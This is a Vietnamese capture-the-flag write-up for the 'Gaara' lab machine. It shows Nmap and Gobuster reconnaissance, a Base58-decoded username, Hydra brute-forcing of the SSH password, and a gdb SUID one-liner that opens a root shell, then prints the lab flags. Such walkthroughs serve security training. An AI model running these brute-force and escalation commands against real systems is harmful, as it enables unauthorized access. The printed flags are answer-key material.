# Gaara

![](images/gaara.png)

![](images/lab_description.png)

**Target:** Lab này yêu cầu chúng ta exploit bằng cách brute-force để tìm thông tin quan trọng, từ đó đăng nhập vào được **SSH**. Sau khi **initial access** thì lợi dụng **SUID misconfiguration** của **`/usr/bin/gdb`** để leo thang đặc quyền lên `root`.

## 1. Recon & Vulnerability Assessment

### Quét cổng bằng Nmap

Đầu tiên, mình dùng Nmap để xác định các cổng mở và dịch vụ trên máy mục tiêu.

```bash
nmap -sCV -p- -T4 -n --min-rate 500 "$TARGET_IP"
```

| Cổng | Trạng thái | Dịch vụ |
| --- | --- | --- |
| `22/tcp` | `open` | SSH |
| `80/tcp` | `open` | HTTP |

![](images/nmap.png)

Mình bắt đầu từ cổng `80` vì có thể khảo sát ứng dụng web trực tiếp. Trang chủ chưa có manh mối để đi tiếp, nên mình chuyển sang dò đường dẫn.

### Đổi wordlist để tìm `/Cryoserver`

Lần đầu mình dùng Gobuster với `common.txt`. Lần quét này không tìm được đường dẫn giúp mình đi tiếp, nên mình đổi sang một wordlist lớn hơn của **SecLists**. Cú pháp tham khảo cho hai lượt quét như sau.

```bash
gobuster dir -u "http://$TARGET_IP/" -w /usr/share/seclists/Discovery/Web-Content/common.txt
```

```bash
gobuster dir -u "http://$TARGET_IP/" -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-big.txt
```

![](images/gobuster1.png)

![](images/gobuster2.png)

> Lượt quét thứ hai mất nhiều thời gian hơn và tìm được đường dẫn **`/Cryoserver`**.

### Kiểm tra source của `/Cryoserver`

Mình mở `/Cryoserver`và mình thấy có ba đường dẫn. Mình mở từng trang và đọc lướt nội dung vì cả ba đều chủ yếu hiển thị văn bản.

```text
/Temari
/Kazekage
/iamGaara
```

Ở trang **`iamGaara`**, mình chú ý đến một chuỗi nằm giữa các đoạn văn bản.

```text
f1MgN9mTf9SNbzRygcU
```

![](images/iamgaara.png)

Mình thử giải mã chuỗi bằng một số kiểu Base. **Base58** cho ra kết quả đọc được.

```text
gaara:ismyname
```

![](images/cyberchef.png)

Mình lấy phần `gaara` làm username để kiểm tra ở dịch vụ SSH đã thấy trong kết quả Nmap.

## 2. Initial Access

### Xác nhận đăng nhập SSH dưới quyền `gaara`

Với username `gaara`, mình dùng Hydra để kiểm tra mật khẩu SSH trong lab. Hydra tìm được một mật khẩu hợp lệ. Mình dùng kết quả đó để đăng nhập và xác nhận đã vào được shell của **`gaara`**.

```bash
hydra -l gaara -P /usr/share/wordlists/rockyou.txt ssh://192.168.151.142 -s 22
```

![](images/hydra.png)

## 3. Privilege Escalation

### Kiểm tra sudo và chuyển sang tìm tệp SUID

Từ shell của `gaara`, mình kiểm tra xem tài khoản hiện tại được phép chạy lệnh nào qua sudo.

```bash
sudo -l
```

![](images/sudo_l.png)

Kết quả không cho mình hướng đi tiếp. Mình chuyển sang liệt kê các tệp có bit SUID. Cú pháp tham khảo để kiểm tra là:

```bash
find / -type f -perm -4000 2>/dev/null
```

![](images/suid.png)

> Trong danh sách có **`/usr/bin/gdb`**.


### Kiểm tra tác động của GDB có SUID

Mình tra mục GDB trên **GTFOBins** để xem việc gán SUID cho trình gỡ lỗi này có thể ảnh hưởng thế nào đến quyền của tiến trình. GDB có thể khởi chạy tiến trình khác. Với cấu hình SUID trong lab, mình thử theo hướng đó và mở được một shell có quyền cao hơn.

```bash
gdb -nx -ex 'python import os; os.execl("/bin/sh", "sh", "-p")' -ex quit
```

Mình kiểm tra tài khoản hiệu lực trong chính phiên shell vừa mở.

```bash
id
whoami
```

> Kết quả trả về **`root`**.

![](images/gdb_suid.png)

## 4. Result

Sau khi xác nhận quyền `root`, mình đọc flag `local.txt` trong thư mục home của `gaara` và `proof.txt` trong thư mục `/root`.

```bash
cat /home/gaara/local.txt
cat /root/proof.txt
```

![](images/flag.png)

## 🚩 Flags

- `local.txt` — **358736e50d525862de0fbdc5e2a83ddd**
- `proof.txt` — **e637e49e6c260341a9d89dfe6f77a997**
